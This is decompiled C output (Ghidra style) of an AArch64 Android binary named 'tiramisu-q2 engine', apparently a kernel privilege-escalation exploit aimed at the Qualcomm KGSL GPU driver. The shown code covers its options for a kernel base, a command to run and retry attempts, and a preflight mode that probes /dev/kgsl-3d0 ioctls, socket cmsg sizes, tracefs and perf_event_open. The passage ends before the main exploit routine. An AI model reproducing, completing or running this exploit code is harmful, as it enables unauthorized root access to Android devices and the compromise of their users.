typedef unsigned char   undefined;

typedef unsigned char    byte;
typedef unsigned char    dwfenc;
typedef unsigned int    dword;
typedef unsigned long    qword;
typedef unsigned int    uint;
typedef unsigned long    ulong;
typedef unsigned long long    ulonglong;
typedef unsigned char    undefined1;
typedef unsigned int    undefined4;
typedef unsigned long    undefined8;
typedef unsigned short    ushort;
typedef unsigned short    word;
typedef struct eh_frame_hdr eh_frame_hdr, *Peh_frame_hdr;

struct eh_frame_hdr {
    byte eh_frame_hdr_version; // Exception Handler Frame Header Version
    dwfenc eh_frame_pointer_encoding; // Exception Handler Frame Pointer Encoding
    dwfenc eh_frame_desc_entry_count_encoding; // Encoding of # of Exception Handler FDEs
    dwfenc eh_frame_table_encoding; // Exception Handler Table Encoding
};

typedef struct fde_table_entry fde_table_entry, *Pfde_table_entry;

struct fde_table_entry {
    dword initial_loc; // Initial Location
    dword data_loc; // Data location
};

typedef ushort sa_family_t;

typedef void _IO_lock_t;

typedef struct _IO_marker _IO_marker, *P_IO_marker;

typedef struct _IO_FILE _IO_FILE, *P_IO_FILE;

typedef long __off_t;

typedef long __off64_t;

typedef ulong size_t;

struct _IO_FILE {
    int _flags;
    char *_IO_read_ptr;
    char *_IO_read_end;
    char *_IO_read_base;
    char *_IO_write_base;
    char *_IO_write_ptr;
    char *_IO_write_end;
    char *_IO_buf_base;
    char *_IO_buf_end;
    char *_IO_save_base;
    char *_IO_backup_base;
    char *_IO_save_end;
    struct _IO_marker *_markers;
    struct _IO_FILE *_chain;
    int _fileno;
    int _flags2;
    __off_t _old_offset;
    ushort _cur_column;
    char _vtable_offset;
    char _shortbuf[1];
    _IO_lock_t *_lock;
    __off64_t _offset;
    void *__pad1;
    void *__pad2;
    void *__pad3;
    void *__pad4;
    size_t __pad5;
    int _mode;
    char _unused2[20];
};

struct _IO_marker {
    struct _IO_marker *_next;
    struct _IO_FILE *_sbuf;
    int _pos;
};

typedef void *__gnuc_va_list;

typedef struct _IO_FILE FILE;

typedef struct sockaddr sockaddr, *Psockaddr;

struct sockaddr {
    sa_family_t sa_family;
    char sa_data[14];
};

typedef struct msghdr msghdr, *Pmsghdr;

typedef uint __socklen_t;

typedef __socklen_t socklen_t;

typedef struct iovec iovec, *Piovec;

struct msghdr {
    void *msg_name;
    socklen_t msg_namelen;
    struct iovec *msg_iov;
    size_t msg_iovlen;
    void *msg_control;
    size_t msg_controllen;
    int msg_flags;
};

struct iovec {
    void *iov_base;
    size_t iov_len;
};

typedef long __ssize_t;

typedef __ssize_t ssize_t;

typedef int __pid_t;

typedef uint __uid_t;

typedef uint __gid_t;

typedef uint __useconds_t;

typedef ulong __cpu_mask;

typedef struct cpu_set_t cpu_set_t, *Pcpu_set_t;

struct cpu_set_t {
    __cpu_mask __bits[16];
};

typedef void (*__sighandler_t)(int);

typedef union pthread_attr_t pthread_attr_t, *Ppthread_attr_t;

union pthread_attr_t {
    char __size[56];
    long __align;
};

typedef ulong pthread_t;

typedef int (*__compar_fn_t)(void *, void *);

typedef struct Elf64_Sym Elf64_Sym, *PElf64_Sym;

struct Elf64_Sym {
    dword st_name;
    byte st_info;
    byte st_other;
    word st_shndx;
    qword st_value;
    qword st_size;
};

typedef struct Elf64_Shdr Elf64_Shdr, *PElf64_Shdr;

typedef enum Elf_SectionHeaderType_AARCH64 {
    SHT_NULL=0,
    SHT_PROGBITS=1,
    SHT_SYMTAB=2,
    SHT_STRTAB=3,
    SHT_RELA=4,
    SHT_HASH=5,
    SHT_DYNAMIC=6,
    SHT_NOTE=7,
    SHT_NOBITS=8,
    SHT_REL=9,
    SHT_SHLIB=10,
    SHT_DYNSYM=11,
    SHT_INIT_ARRAY=14,
    SHT_FINI_ARRAY=15,
    SHT_PREINIT_ARRAY=16,
    SHT_GROUP=17,
    SHT_SYMTAB_SHNDX=18,
    SHT_ANDROID_REL=1610612737,
    SHT_ANDROID_RELA=1610612738,
    SHT_GNU_ATTRIBUTES=1879048181,
    SHT_GNU_HASH=1879048182,
    SHT_GNU_LIBLIST=1879048183,
    SHT_CHECKSUM=1879048184,
    SHT_SUNW_move=1879048186,
    SHT_SUNW_COMDAT=1879048187,
    SHT_SUNW_syminfo=1879048188,
    SHT_GNU_verdef=1879048189,
    SHT_GNU_verneed=1879048190,
    SHT_GNU_versym=1879048191,
    SHT_AARCH64_ATTRIBUTES=1879048195
} Elf_SectionHeaderType_AARCH64;

struct Elf64_Shdr {
    dword sh_name;
    enum Elf_SectionHeaderType_AARCH64 sh_type;
    qword sh_flags;
    qword sh_addr;
    qword sh_offset;
    qword sh_size;
    dword sh_link;
    dword sh_info;
    qword sh_addralign;
    qword sh_entsize;
};

typedef struct Elf64_Phdr Elf64_Phdr, *PElf64_Phdr;

typedef enum Elf_ProgramHeaderType_AARCH64 {
    PT_NULL=0,
    PT_LOAD=1,
    PT_DYNAMIC=2,
    PT_INTERP=3,
    PT_NOTE=4,
    PT_SHLIB=5,
    PT_PHDR=6,
    PT_TLS=7,
    PT_GNU_EH_FRAME=1685382480,
    PT_GNU_STACK=1685382481,
    PT_GNU_RELRO=1685382482,
    PT_AARCH64_ARCHEXT=1879048192
} Elf_ProgramHeaderType_AARCH64;

struct Elf64_Phdr {
    enum Elf_ProgramHeaderType_AARCH64 p_type;
    dword p_flags;
    qword p_offset;
    qword p_vaddr;
    qword p_paddr;
    qword p_filesz;
    qword p_memsz;
    qword p_align;
};

typedef struct Elf64_Ehdr Elf64_Ehdr, *PElf64_Ehdr;

struct Elf64_Ehdr {
    byte e_ident_magic_num;
    char e_ident_magic_str[3];
    byte e_ident_class;
    byte e_ident_data;
    byte e_ident_version;
    byte e_ident_osabi;
    byte e_ident_abiversion;
    byte e_ident_pad[7];
    word e_type;
    word e_machine;
    dword e_version;
    qword e_entry;
    qword e_phoff;
    qword e_shoff;
    dword e_flags;
    word e_ehsize;
    word e_phentsize;
    word e_phnum;
    word e_shentsize;
    word e_shnum;
    word e_shstrndx;
};

typedef struct Elf64_Rela Elf64_Rela, *PElf64_Rela;

struct Elf64_Rela {
    qword r_offset; // location to apply the relocation action
    qword r_info; // the symbol table index and the type of relocation
    qword r_addend; // a constant addend used to compute the relocatable field value
};

typedef struct Elf64_Dyn_AARCH64 Elf64_Dyn_AARCH64, *PElf64_Dyn_AARCH64;

typedef enum Elf64_DynTag_AARCH64 {
    DT_NULL=0,
    DT_NEEDED=1,
    DT_PLTRELSZ=2,
    DT_PLTGOT=3,
    DT_HASH=4,
    DT_STRTAB=5,
    DT_SYMTAB=6,
    DT_RELA=7,
    DT_RELASZ=8,
    DT_RELAENT=9,
    DT_STRSZ=10,
    DT_SYMENT=11,
    DT_INIT=12,
    DT_FINI=13,
    DT_SONAME=14,
    DT_RPATH=15,
    DT_SYMBOLIC=16,
    DT_REL=17,
    DT_RELSZ=18,
    DT_RELENT=19,
    DT_PLTREL=20,
    DT_DEBUG=21,
    DT_TEXTREL=22,
    DT_JMPREL=23,
    DT_BIND_NOW=24,
    DT_INIT_ARRAY=25,
    DT_FINI_ARRAY=26,
    DT_INIT_ARRAYSZ=27,
    DT_FINI_ARRAYSZ=28,
    DT_RUNPATH=29,
    DT_FLAGS=30,
    DT_PREINIT_ARRAY=32,
    DT_PREINIT_ARRAYSZ=33,
    DT_RELRSZ=35,
    DT_RELR=36,
    DT_RELRENT=37,
    DT_ANDROID_REL=1610612751,
    DT_ANDROID_RELSZ=1610612752,
    DT_ANDROID_RELA=1610612753,
    DT_ANDROID_RELASZ=1610612754,
    DT_ANDROID_RELR=1879040000,
    DT_ANDROID_RELRSZ=1879040001,
    DT_ANDROID_RELRENT=1879040003,
    DT_GNU_PRELINKED=1879047669,
    DT_GNU_CONFLICTSZ=1879047670,
    DT_GNU_LIBLISTSZ=1879047671,
    DT_CHECKSUM=1879047672,
    DT_PLTPADSZ=1879047673,
    DT_MOVEENT=1879047674,
    DT_MOVESZ=1879047675,
    DT_FEATURE_1=1879047676,
    DT_POSFLAG_1=1879047677,
    DT_SYMINSZ=1879047678,
    DT_SYMINENT=1879047679,
    DT_GNU_XHASH=1879047924,
    DT_GNU_HASH=1879047925,
    DT_TLSDESC_PLT=1879047926,
    DT_TLSDESC_GOT=1879047927,
    DT_GNU_CONFLICT=1879047928,
    DT_GNU_LIBLIST=1879047929,
    DT_CONFIG=1879047930,
    DT_DEPAUDIT=1879047931,
    DT_AUDIT=1879047932,
    DT_PLTPAD=1879047933,
    DT_MOVETAB=1879047934,
    DT_SYMINFO=1879047935,
    DT_VERSYM=1879048176,
    DT_RELACOUNT=1879048185,
    DT_RELCOUNT=1879048186,
    DT_FLAGS_1=1879048187,
    DT_VERDEF=1879048188,
    DT_VERDEFNUM=1879048189,
    DT_VERNEED=1879048190,
    DT_VERNEEDNUM=1879048191,
    DT_AUXILIARY=2147483645,
    DT_FILTER=2147483647
} Elf64_DynTag_AARCH64;

struct Elf64_Dyn_AARCH64 {
    enum Elf64_DynTag_AARCH64 d_tag;
    qword d_val;
};

typedef struct ElfNote_8_132 ElfNote_8_132, *PElfNote_8_132;

struct ElfNote_8_132 {
    dword namesz; // Length of name field
    dword descsz; // Length of description field
    dword type; // Vendor specific type
    char name[8]; // Vendor name
    byte description[132]; // Blob value
};



undefined FUN_0010c430;
undefined DAT_00118b70;
undefined FUN_0010c39c;
char DAT_00118b78;
ulong DAT_00118b80;
undefined8 DAT_00118b88;
char DAT_00118b7c;
uint DAT_00118b40;
int DAT_00118b44;
int DAT_00118b48;
byte DAT_00118b90;
int DAT_00118b4c;
int DAT_00118b50;
int DAT_00118b58;
long DAT_00118b98;
long DAT_00118ba0;
long DAT_00118ba8;
uint DAT_00118b54;
undefined4 DAT_00118bb0;
undefined4 DAT_00118c34;
undefined stdout;
int DAT_00118c3c;
undefined4 DAT_00118c40;
undefined4 DAT_00118c44;
undefined DAT_00102c37;
undefined8 DAT_00103038;
undefined4 DAT_00118bb4;
undefined FUN_0010dff0;
undefined FUN_0010e0fc;
undefined8 DAT_00118c48;
undefined8 DAT_00118c50;
undefined8 DAT_00118c58;
undefined8 DAT_00118c60;
long DAT_00118c70;
ulong DAT_00118c68;
undefined8 DAT_00118c78;
undefined UNK_001030a0;
int DAT_00118b40;
undefined DAT_001019bd;
undefined DAT_00101f25;
undefined DAT_00101f28;
int DAT_00118c40;
undefined4 DAT_00118c3c;
int DAT_00118c44;
undefined DAT_001027a1;
char *DAT_00118b88;
undefined DAT_00102d80;
undefined FUN_0010fa04;
int DAT_00118b54;
long DAT_00118b80;
long DAT_00118c60;
long DAT_00118c48;
long DAT_00118c50;
long DAT_00118c58;
undefined8 DAT_00118c80;
undefined DAT_00118c90;
uint DAT_00118b5c;
int DAT_00118b60;
int DAT_00118b64;
uint DAT_00118b68;
uint DAT_0013fd80;
char *DAT_00118c68;
uint DAT_0013fd84;
long DAT_0013fd88;
char *DAT_0013fd98;
long DAT_0013fda0;
char *DAT_0013fda8;
long DAT_0013fdb0;
long DAT_0013fd90;
ulong DAT_0013fdb8;
int DAT_0013fdc0;
undefined4 DAT_0013fdc4;
undefined4 DAT_0013fdc8;
undefined DAT_0013fecc;
undefined DAT_0013fedc;
undefined DAT_0013feec;
undefined DAT_0013fefc;
undefined DAT_0013ff0c;
undefined DAT_0013ff1c;
undefined DAT_0013ff2c;
undefined DAT_0013ff3c;
undefined4 DAT_0013fdcc;
undefined DAT_0013fddc;
undefined DAT_0013fdec;
undefined DAT_0013fdfc;
undefined DAT_0013fe0c;
undefined DAT_0013fe1c;
undefined DAT_0013fe2c;
undefined DAT_0013fe3c;
undefined DAT_0013fe4c;
undefined DAT_0013fe5c;
undefined DAT_0013fe6c;
undefined DAT_0013fe7c;
undefined DAT_0013fe8c;
undefined DAT_0013fe9c;
undefined DAT_0013feac;
undefined DAT_0013febc;
uint DAT_0013ff4c;
char *DAT_00118c78;
undefined4 DAT_001bff90;
undefined4 DAT_001bff50;
undefined DAT_00101df4;
undefined DAT_00102066;
undefined FUN_0010f91c;
undefined DAT_001025d4;
undefined FUN_0010f9e8;
undefined DAT_00102ad1;
undefined8 DAT_0013ff50;
undefined4 DAT_001bff94;
undefined8 UNK_0013fdd4;
undefined8 UNK_0013fde4;
undefined8 UNK_0013fdf4;
undefined8 UNK_0013fe04;
undefined8 UNK_0013fe14;
undefined8 UNK_0013fe24;
undefined8 UNK_0013fe34;
undefined8 UNK_0013fe44;
undefined8 UNK_0013fe54;
undefined8 UNK_0013fe64;
undefined8 UNK_0013fe74;
undefined8 UNK_0013fe84;
undefined8 UNK_0013fe94;
undefined8 UNK_0013fea4;
undefined8 UNK_0013feb4;
undefined8 UNK_0013fec4;
undefined8 UNK_0013fed4;
undefined8 UNK_0013fee4;
undefined8 UNK_0013fef4;
undefined8 UNK_0013ff04;
undefined8 UNK_0013ff14;
undefined8 UNK_0013ff24;
undefined8 UNK_0013ff34;
undefined8 UNK_0013ff44;
int DAT_0013fdc4;
int DAT_0013fdc8;
undefined4 DAT_0013fdc0;
char DAT_001c0090;
undefined1 DAT_001c0090;
long DAT_001c0098;
undefined DAT_00101600;
undefined DAT_00101530;
undefined DAT_001015a0;
undefined DAT_001015f0;
undefined DAT_00101640;
undefined DAT_00101650;
undefined DAT_00101560;
undefined DAT_00101490;
undefined DAT_00101520;
ulong DAT_001c0098;

void entry(void)

{
  FUN_0010c344();
  return;
}



// WARNING: Removing unreachable block (ram,0x0010c380)

void FUN_0010c344(undefined8 param_1)

{
  code *UNRECOVERED_JUMPTABLE;
  undefined8 local_40;
  undefined8 uStack_38;
  undefined8 local_30;
  undefined8 uStack_28;
  undefined8 uStack_20;
  undefined8 uStack_18;
  
  uStack_28 = 0;
  uStack_18 = 0;
  uStack_20 = 0;
  uStack_38 = 0;
  local_40 = 0;
  local_30 = 0;
  UNRECOVERED_JUMPTABLE = (code *)__libc_init(param_1,0,FUN_0010c430,&local_40);
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    return;
  }
                    // WARNING: Could not recover jumptable at 0x0010c3a8. Too many branches
                    // WARNING: Treating indirect jump as call
  (*UNRECOVERED_JUMPTABLE)();
  return;
}



void FUN_0010c39c(code *UNRECOVERED_JUMPTABLE)

{
  if (UNRECOVERED_JUMPTABLE != (code *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0010c3a8. Too many branches
                    // WARNING: Treating indirect jump as call
    (*UNRECOVERED_JUMPTABLE)();
    return;
  }
  return;
}



void FUN_0010c3b0(undefined8 param_1)

{
  __cxa_atexit(FUN_0010c39c,param_1,&DAT_00118b70);
  return;
}



void FUN_0010c3cc(void)

{
  __register_atfork();
  return;
}



// WARNING: Removing unreachable block (ram,0x0010c404)
// WARNING: Removing unreachable block (ram,0x0010c408)

void FUN_0010c3dc(void)

{
  return;
}



// WARNING: Type propagation algorithm not settling
// WARNING: Globals starting with '_' overlap smaller symbols at the same address

ulong FUN_0010c430(int param_1,undefined8 *param_2)

{
  cpu_set_t *pcVar1;
  bool bVar2;
  int iVar3;
  __pid_t _Var4;
  __uid_t _Var5;
  int iVar6;
  int iVar7;
  uint uVar8;
  undefined4 *puVar9;
  int *piVar10;
  ssize_t sVar11;
  char *pcVar12;
  undefined8 uVar13;
  void *__s;
  ulong uVar14;
  ulong uVar15;
  ulong uVar16;
  ulong uVar17;
  __cpu_mask _Var18;
  long lVar19;
  int iVar20;
  char *pcVar21;
  cpu_set_t *local_1190;
  char *local_1188;
  undefined8 local_1180;
  undefined8 *puStack_1178;
  undefined8 local_1170;
  undefined8 uStack_1168;
  ulong local_1160;
  undefined8 uStack_1158;
  undefined8 uStack_1150;
  undefined4 local_1148;
  undefined4 local_1144;
  undefined8 local_1140;
  undefined8 uStack_1138;
  undefined8 uStack_1130;
  undefined8 uStack_1128;
  ulong local_1120;
  pthread_t local_1118;
  iovec local_1110;
  undefined8 local_1100;
  undefined8 uStack_10f8;
  ulong local_10f0;
  undefined8 uStack_10e8;
  cpu_set_t local_10e0;
  undefined8 uStack_1060;
  undefined8 local_1058;
  undefined8 uStack_1050;
  undefined8 local_1048;
  undefined8 uStack_1040;
  undefined8 local_1038;
  undefined8 uStack_1030;
  undefined8 local_1028;
  msghdr local_e0;
  undefined8 uStack_a8;
  undefined8 uStack_a0;
  undefined4 uStack_98;
  undefined4 local_94;
  undefined4 uStack_90;
  undefined8 uStack_8c;
  undefined8 local_78;
  
  setvbuf(_stdout,(char *)0x0,2,0);
  signal(1,(__sighandler_t)0x1);
  signal(0xd,(__sighandler_t)0x1);
  local_10e0.__bits[0xf] = 0;
  local_10e0.__bits[0] = 1;
  local_10e0.__bits[0xe] = 0;
  local_10e0.__bits[0xd] = 0;
  local_10e0.__bits[0xc] = 0;
  local_10e0.__bits[0xb]._0_4_ = 0;
  local_10e0.__bits[0xb]._4_4_ = 0;
  local_10e0.__bits[10]._0_4_ = 0;
  local_10e0.__bits[10]._4_4_ = 0;
  local_10e0.__bits[9]._0_4_ = 0;
  local_10e0.__bits[9]._4_4_ = 0;
  local_10e0.__bits[8] = 0;
  local_10e0.__bits[7] = 0;
  local_10e0.__bits[6] = 0;
  local_10e0.__bits[5] = 0;
  local_10e0.__bits[4] = 0;
  local_10e0.__bits[3] = 0;
  local_10e0.__bits[2] = 0;
  local_10e0.__bits[1] = 0;
  iVar3 = sched_setaffinity(0,0x80,&local_10e0);
  if (iVar3 != 0) {
    local_10e0.__bits[0xf] = 0;
    local_10e0.__bits[0] = 2;
    local_10e0.__bits[0xe] = 0;
    local_10e0.__bits[0xd] = 0;
    local_10e0.__bits[0xc] = 0;
    local_10e0.__bits[0xb]._0_4_ = 0;
    local_10e0.__bits[0xb]._4_4_ = 0;
    local_10e0.__bits[10]._0_4_ = 0;
    local_10e0.__bits[10]._4_4_ = 0;
    local_10e0.__bits[9]._0_4_ = 0;
    local_10e0.__bits[9]._4_4_ = 0;
    local_10e0.__bits[8] = 0;
    local_10e0.__bits[7] = 0;
    local_10e0.__bits[6] = 0;
    local_10e0.__bits[5] = 0;
    local_10e0.__bits[4] = 0;
    local_10e0.__bits[3] = 0;
    local_10e0.__bits[2] = 0;
    local_10e0.__bits[1] = 0;
    sched_setaffinity(0,0x80,&local_10e0);
  }
  if (param_1 < 2) {
    local_1190 = (cpu_set_t *)0x0;
    local_1188 = (char *)0x0;
  }
  else {
    uVar17 = 1;
    local_1190 = (cpu_set_t *)0x0;
    local_1188 = (char *)0x0;
    do {
      pcVar21 = (char *)param_2[(int)uVar17];
      iVar3 = strcmp(pcVar21,"--preflight");
      if (iVar3 == 0) {
        DAT_00118b78 = '\x01';
      }
      else {
        iVar3 = strcmp(pcVar21,"--dump");
        if (iVar3 == 0) {
          DAT_00118b7c = '\x01';
        }
        else {
          lVar19 = (long)(int)uVar17;
          iVar3 = strcmp(pcVar21,"-b");
          if ((iVar3 == 0) && (uVar15 = lVar19 + 1, (int)uVar15 < param_1)) {
            local_1190 = (cpu_set_t *)param_2[uVar15];
            uVar17 = uVar15 & 0xffffffff;
          }
          else {
            iVar3 = strcmp(pcVar21,"-k");
            if ((iVar3 == 0) && (uVar15 = lVar19 + 1, (int)uVar15 < param_1)) {
              DAT_00118b80 = strtoull((char *)param_2[uVar15],(char **)0x0,0x10);
              uVar17 = uVar15 & 0xffffffff;
            }
            else {
              iVar3 = strcmp(pcVar21,"-c");
              if ((iVar3 == 0) && (uVar15 = lVar19 + 1, (int)uVar15 < param_1)) {
                DAT_00118b88 = param_2[uVar15];
                uVar17 = uVar15 & 0xffffffff;
              }
              else {
                iVar3 = strcmp(pcVar21,"-n");
                if (iVar3 != 0) {
                  iVar3 = strcmp(pcVar21,"-l");
                  if ((iVar3 == 0) && (uVar15 = lVar19 + 1, (int)uVar15 < param_1)) {
                    local_1188 = (char *)param_2[uVar15];
                    uVar17 = uVar15 & 0xffffffff;
                  }
                  else {
                    iVar3 = strcmp(pcVar21,"--once");
                    if (iVar3 == 0) {
                      DAT_00118b90 = 1;
                    }
                    else {
                      iVar3 = strcmp(pcVar21,"--attempts");
                      if ((iVar3 == 0) && (uVar17 = lVar19 + 1, (int)uVar17 < param_1)) {
                        DAT_00118b40 = atoi((char *)param_2[uVar17]);
                      }
                      else {
                        iVar3 = strcmp(pcVar21,"--watchdog");
                        if ((iVar3 == 0) && (uVar17 = lVar19 + 1, (int)uVar17 < param_1)) {
                          DAT_00118b44 = atoi((char *)param_2[uVar17]);
                        }
                        else {
                          iVar3 = strcmp(pcVar21,"--mem-floor");
                          if ((iVar3 != 0) || (uVar17 = lVar19 + 1, param_1 <= (int)uVar17)) {
                            FUN_0010d61c("[-] unknown argument: %s\n",pcVar21);
                            pcVar12 = (char *)*param_2;
                            pcVar21 = 
                            "    usage: %s [--dump] [--preflight] [--once] [--attempts N]\n           [--watchdog SEC] [--mem-floor MB] [-b build]\n           [-k kbase_hex] [-c cmd] [-n] [-l logpath]\n"
                            ;
                            goto LAB_0010cea0;
                          }
                          DAT_00118b48 = atoi((char *)param_2[uVar17]);
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
      uVar8 = (int)uVar17 + 1;
      uVar17 = (ulong)uVar8;
    } while ((int)uVar8 < param_1);
  }
  if ((int)DAT_00118b40 < 1) {
    DAT_00118b40 = 1;
  }
  else if (0x20 < DAT_00118b40) {
    DAT_00118b40 = 0x20;
  }
  if (DAT_00118b44 < 0xf) {
    DAT_00118b44 = 0xf;
  }
  pcVar21 = "/data/local/tmp/q2.log";
  if (local_1188 != (char *)0x0) {
    pcVar21 = local_1188;
  }
  DAT_00118b4c = open(pcVar21,0x101441,0x1a4);
  if ((DAT_00118b4c < 0) && (DAT_00118b4c = open(pcVar21,0x101241,0x1a4), DAT_00118b4c < 0)) {
    puVar9 = (undefined4 *)__errno();
    FUN_0010d61c("[!] open(%s) failed errno=%d; file logging disabled\n",pcVar21,*puVar9);
  }
  if (DAT_00118b50 < 0) {
    DAT_00118b50 = open("/dev/kmsg",1);
    if (DAT_00118b50 < 0) {
      piVar10 = (int *)__errno();
      iVar3 = *piVar10;
      pcVar12 = strerror(iVar3);
      FUN_0010d61c("[!] /dev/kmsg not writable (errno=%d %s); kmsg sink disabled\n",iVar3,pcVar12);
    }
    else {
      FUN_0010d61c("[*] /dev/kmsg opened (fd=%d)\n",DAT_00118b50);
    }
  }
  _Var4 = getpid();
  _Var5 = getuid();
  FUN_0010d61c("[*] tiramisu-q2 engine (TEMP ONLY, no persistence)  pid=%d uid=%d\n",_Var4,_Var5);
  FUN_0010d61c("[*] log file: %s (fd=%d)\n",pcVar21,DAT_00118b4c);
  FUN_0010d61c("[*] kmsg fd: %d\n",DAT_00118b50);
  if (DAT_00118b78 == '\x01') {
    FUN_0010d61c("=== preflight (no exploit, no target loaded) ===\n");
    _Var5 = getuid();
    FUN_0010d61c("[*] uid=%d\n",_Var5);
    iVar3 = open("/proc/self/attr/current",0);
    if (-1 < iVar3) {
      local_10e0.__bits[1] = 0;
      local_10e0.__bits[0] = 0;
      local_10e0.__bits[3] = 0;
      local_10e0.__bits[2] = 0;
      local_10e0.__bits[5] = 0;
      local_10e0.__bits[4] = 0;
      local_10e0.__bits[7] = 0;
      local_10e0.__bits[6] = 0;
      local_10e0.__bits[9]._0_4_ = 0;
      local_10e0.__bits[9]._4_4_ = 0;
      local_10e0.__bits[8] = 0;
      local_10e0.__bits[0xb]._0_4_ = 0;
      local_10e0.__bits[0xb]._4_4_ = 0;
      local_10e0.__bits[10]._0_4_ = 0;
      local_10e0.__bits[10]._4_4_ = 0;
      local_10e0.__bits[0xd] = 0;
      local_10e0.__bits[0xc] = 0;
      local_10e0.__bits[0xf] = 0;
      local_10e0.__bits[0xe] = 0;
      read(iVar3,&local_10e0,0x7f);
      close(iVar3);
      FUN_0010d61c("[*] ctx=%s\n",&local_10e0);
    }
    piVar10 = (int *)__errno();
    *piVar10 = 0;
    DAT_00118b58 = open("/dev/kgsl-3d0",2);
    if (DAT_00118b58 < 0) {
      pcVar21 = strerror(*piVar10);
    }
    else {
      pcVar21 = "ok";
    }
    FUN_0010d61c("[*] open /dev/kgsl-3d0: %s (errno=%d)\n",pcVar21,*piVar10);
    iVar3 = DAT_00118b58;
    if (DAT_00118b58 < 0) {
      return 1;
    }
    local_1140 = 0x16;
    *piVar10 = 0;
    iVar3 = ioctl(iVar3,0xc0080913,&local_1140);
    FUN_0010d61c("[*] CTX_CREATE flags=0x%x r=%d errno=%d id=%u\n",0x16,iVar3,*piVar10,
                 local_1140._4_4_);
    if (iVar3 == 0) {
      local_10e0.__bits[0] = CONCAT44(local_10e0.__bits[0]._4_4_,local_1140._4_4_);
      ioctl(DAT_00118b58,0x40040914,&local_10e0);
    }
    puStack_1178 = (undefined8 *)0xc000000;
    local_1180 = 0x1000;
    uStack_1168 = 0;
    local_1170 = 0;
    uStack_1158 = 0;
    local_1160 = 0;
    *piVar10 = 0;
    iVar3 = ioctl(DAT_00118b58,0xc0300945,&local_1180);
    FUN_0010d61c("[*] GPUOBJ_ALLOC r=%d errno=%d id=%u\n",iVar3,*piVar10,local_1160 & 0xffffffff);
    iVar3 = socketpair(1,1,0,(int *)&local_78);
    if (iVar3 == 0) {
      local_1110.iov_base = &local_1118;
      local_1110.iov_len = 1;
      local_e0.msg_iov = &local_1110;
      local_1028 = 0;
      local_10e0.__bits[0] = 0xc0;
      local_e0.msg_iovlen = 1;
      local_e0.msg_control = &local_10e0;
      uStack_1030 = 0;
      local_1038 = 0;
      uStack_1040 = 0;
      local_1048 = 0;
      uStack_1050 = 0;
      local_1058 = 0;
      uStack_1060 = 0;
      local_10e0.__bits[0xf] = 0;
      local_10e0.__bits[0xe] = 0;
      local_10e0.__bits[0xd] = 0;
      local_10e0.__bits[0xc] = 0;
      local_10e0.__bits[0xb]._0_4_ = 0;
      local_10e0.__bits[0xb]._4_4_ = 0;
      local_10e0.__bits[10]._0_4_ = 0;
      local_10e0.__bits[10]._4_4_ = 0;
      local_10e0.__bits[9]._0_4_ = 0;
      local_10e0.__bits[9]._4_4_ = 0;
      local_10e0.__bits[8] = 0;
      local_10e0.__bits[7] = 0;
      local_10e0.__bits[6] = 0;
      local_10e0.__bits[5] = 0;
      local_10e0.__bits[4] = 0;
      local_10e0.__bits[3] = 0;
      local_10e0.__bits[2] = 0;
      local_10e0.__bits[1] = 0;
      local_1118._0_1_ = 0;
      local_e0.msg_controllen = 0xc0;
      local_e0.msg_flags = 0;
      local_e0._52_4_ = 0;
      local_e0.msg_namelen = 0;
      local_e0._12_4_ = 0;
      local_e0.msg_name = (void *)0x0;
      *piVar10 = 0;
      sVar11 = sendmsg((int)local_78,&local_e0,0x40);
      FUN_0010d61c("[*] 192B cmsg sendmsg r=%zd errno=%d\n",sVar11,*piVar10);
      close((int)local_78);
      close(local_78._4_4_);
    }
    *piVar10 = 0;
    iVar3 = access("/sys/kernel/tracing/events/sched/sched_blocked_reason/format",4);
    if (iVar3 == 0) {
      FUN_0010d61c("[*] tracefs: %s readable\n",
                   "/sys/kernel/tracing/events/sched/sched_blocked_reason/format");
    }
    else {
      iVar3 = *piVar10;
      pcVar21 = strerror(iVar3);
      FUN_0010d61c("[*] tracefs: %s NOT readable (errno=%d %s)\n",
                   "/sys/kernel/tracing/events/sched/sched_blocked_reason/format",iVar3,pcVar21);
    }
    uStack_1060 = 0;
    local_10e0.__bits[4] = 0;
    local_10e0.__bits[7] = 0;
    local_10e0.__bits[6] = 0;
    local_10e0.__bits[9]._0_4_ = 0;
    local_10e0.__bits[9]._4_4_ = 0;
    local_10e0.__bits[8] = 0;
    local_10e0.__bits[0xb]._0_4_ = 0;
    local_10e0.__bits[0xb]._4_4_ = 0;
    local_10e0.__bits[10]._0_4_ = 0;
    local_10e0.__bits[10]._4_4_ = 0;
    local_10e0.__bits[0xd] = 0;
    local_10e0.__bits[0xc] = 0;
    local_10e0.__bits[0xf] = 0;
    local_10e0.__bits[0xe] = 0;
    local_10e0.__bits[0] = 0x8800000001;
    local_10e0.__bits[1] = 1;
    local_10e0.__bits[3] = 0x20;
    local_10e0.__bits[2] = 1000000;
    local_10e0.__bits[5] = 1;
    *piVar10 = 0;
    lVar19 = syscall(0xf1,&local_10e0,0,0xffffffff,0xffffffff,0);
    if ((int)lVar19 < 0) {
      pcVar21 = strerror(*piVar10);
      FUN_0010d61c("[*] perf_event_open: %s (errno=%d)\n",pcVar21,*piVar10);
    }
    else {
      FUN_0010d61c("[*] perf_event_open: %s (errno=%d)\n",&DAT_00102c37);
      close((int)lVar19);
    }
    FUN_0010d61c("[*] preflight done\n");
    close(DAT_00118b58);
    return 0;
  }
  if (DAT_00118b7c == '\x01') {
    local_10e0.__bits[10]._4_4_ = 0;
    local_10e0.__bits[0xb]._0_4_ = 0;
    local_10e0.__bits[10]._0_4_ = 0;
    local_10e0.__bits[3] = 0;
    local_10e0.__bits[2] = 0;
    local_10e0.__bits[5] = 0;
    local_10e0.__bits[4] = 0;
    local_10e0.__bits[7] = 0;
    local_10e0.__bits[6] = 0;
    local_10e0.__bits[9]._0_4_ = 0;
    local_10e0.__bits[9]._4_4_ = 0;
    local_10e0.__bits[8] = 0;
    local_10e0.__bits[1] = 0;
    local_10e0.__bits[0] = 0;
    __system_property_get("ro.build.version.incremental",&local_10e0);
    if ((char)local_10e0.__bits[0] == '\0') {
      uVar8 = 1;
      pcVar21 = "[-] ro.build.version.incremental is empty\n";
    }
    else {
      iVar3 = FUN_0010d734(&local_10e0);
      if (iVar3 != 0) {
        return 1;
      }
      uVar8 = 0;
      pcVar21 = "[*] --dump: values above, exiting without triggering exploit\n";
    }
    FUN_0010d61c(pcVar21);
    return (ulong)uVar8;
  }
  uStack_8c = 0;
  uStack_90 = 0;
  local_e0.msg_iovlen = 0;
  local_e0.msg_iov = (iovec *)0x0;
  local_e0.msg_controllen = 0;
